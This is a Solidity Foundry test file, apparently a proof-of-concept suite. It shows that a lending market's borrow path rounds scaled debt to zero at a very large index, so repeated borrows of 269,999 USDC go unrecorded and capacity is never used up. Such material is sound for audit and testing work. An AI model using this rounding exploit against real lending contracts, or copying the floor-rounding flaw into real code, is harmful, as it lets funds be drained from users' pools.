// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import {Token} from "../src/Token.sol";
import {IToken, RateModel} from "../src/RateModel.sol";
import {IFeed, PriceOracle} from "../src/PriceOracle.sol";
import {LendingMarket} from "../src/LendingMarket.sol";

contract MockFeed {
    int256 public answer;
    uint8 public decimals = 8;

    constructor(int256 a) {
        answer = a;
    }

    function latestAnswer() external view returns (int256) {
        return answer;
    }
}

/// @notice Attacks the borrow path of the hardened market. The safe twin only
///         rounds the withdraw conversion up; borrow still converts underlying
///         to scaled debt with a floor, which at a 2.7e38 index rounds a whole
///         borrow to zero scaled wei.
contract Attack is Test {
    Token usdc;
    RateModel model;
    PriceOracle oracle;
    LendingMarket market;

    address treasury = address(0x7);

    uint256 constant INDEX = 2.7e38;
    uint256 constant LEGACY_CASH = 1_500_000e6;
    uint256 constant LEGACY_SCALED = 5;

    function setUp() public {
        usdc = new Token("USD Coin", "USDC", 6);
        model = new RateModel();
        oracle = new PriceOracle();
        oracle.setFeed(address(usdc), IFeed(address(new MockFeed(1e8))), 1 days);

        usdc.mint(treasury, LEGACY_CASH);
        vm.startPrank(treasury);
        market = new LendingMarket(IToken(address(usdc)), model, oracle, INDEX);
        usdc.approve(address(market), LEGACY_CASH);
        market.importSupplyBook(LEGACY_CASH, LEGACY_SCALED, INDEX);
        vm.stopPrank();

        usdc.mint(address(this), 600_000e6);
        usdc.approve(address(market), type(uint256).max);
    }

    function _recordedDebt() internal view returns (uint256) {
        return (market.scaledDebtOf(address(this)) * market.liquidityIndex()) / 1e27;
    }

    /// One scaled wei is worth 270,000e6 underlying at this index, so any borrow
    /// below that converts to zero scaled debt and is never recorded.
    function test_B1_SubScaledBorrowIsFree() public {
        uint256 cashOut = 0;

        market.depositCollateral(500_000e6);
        for (uint256 i = 0; i < 5; i++) {
            uint256 want = 269_999e6;
            (bool ok,) = address(market).call(abi.encodeCall(LendingMarket.borrow, (want)));
            if (!ok) break;
            cashOut += want;
        }

        uint256 recorded = _recordedDebt();
        emit log_named_uint("underlying borrowed", cashOut);
        emit log_named_uint("recorded debt", recorded);
        emit log_named_uint("pool cash left", market.cash());

        assertGe(recorded, cashOut, "borrowed underlying with no scaled debt recorded");
        assertGe(_recordedDebt() == 0 ? 0 : 1, 1, "debt bookkeeping");
    }

    /// The same hole lets the attacker reopen capacity forever: recorded debt
    /// does not grow, so borrowCapacity never shrinks.
    function test_B2_CapacityNeverConsumed() public {
        market.depositCollateral(500_000e6);
        uint256 capBefore = (oracle.valueOf(address(usdc), 500_000e6) * 8) / 10;
        (bool ok,) = address(market).call(abi.encodeCall(LendingMarket.borrow, (269_999e6)));
        uint256 capAfter = (oracle.valueOf(address(usdc), market.collateralOf(address(this))) * 8) / 10
            - (market.scaledDebtOf(address(this)) * market.liquidityIndex()) / 1e27;
        emit log_named_uint("capacity before", capBefore);
        emit log_named_uint("capacity after borrow", capAfter);
        if (ok) {
            assertLt(capAfter, capBefore, "borrow did not consume capacity");
        }
    }

    /// A borrower must be able to clear the position it opened, including after
    /// interest has been folded into the index.
    function test_B4_FullRepayAfterAccrual() public {
        market.depositCollateral(500_000e6);
        (bool okBorrow,) = address(market).call(abi.encodeCall(LendingMarket.borrow, (270_000e6)));
        require(okBorrow, "borrow");
        vm.warp(block.timestamp + 30 days);
        market.accrue();
        uint256 debt = (market.scaledDebtOf(address(this)) * market.liquidityIndex()) / 1e27;
        usdc.mint(address(this), 10_000e6); // interest on top of the principal
        emit log_named_uint("debt after accrual", debt);
        emit log_named_uint("index", market.liquidityIndex());
        emit log_named_uint("scaled before", market.scaledDebtOf(address(this)));
        emit log_named_uint("cash held", usdc.balanceOf(address(this)));
        (bool okRepay,) = address(market).call(abi.encodeCall(LendingMarket.repay, (debt)));
        emit log_named_uint("scaled debt left", market.scaledDebtOf(address(this)));
        emit log_named_uint("total borrows left", market.totalBorrows());
        assertTrue(okRepay, "repay reverted");
        assertEq(market.scaledDebtOf(address(this)), 0, "debt not cleared");
    }

    /// Sanity: an ordinary borrow at a 1:1 index still records exact debt.
    function test_B3_ExactIndexBorrowIsRecorded() public {
        LendingMarket fresh;
        vm.startPrank(treasury);
        usdc.mint(treasury, 1_000_000e6);
        usdc.approve(address(market), type(uint256).max);
        fresh = new LendingMarket(IToken(address(usdc)), model, oracle, 1e27);
        usdc.approve(address(fresh), type(uint256).max);
        vm.stopPrank();

        usdc.mint(address(this), 100_000e6);
        usdc.approve(address(fresh), type(uint256).max);
        fresh.deposit(50_000e6);
        fresh.depositCollateral(50_000e6);
        uint256 cap = (oracle.valueOf(address(usdc), 50_000e6) * 8) / 10;
        fresh.borrow(cap);
        uint256 recorded = (fresh.scaledDebtOf(address(this)) * fresh.liquidityIndex()) / 1e27;
        assertEq(recorded, cap, "1:1 borrow must record exact debt");
    }
}
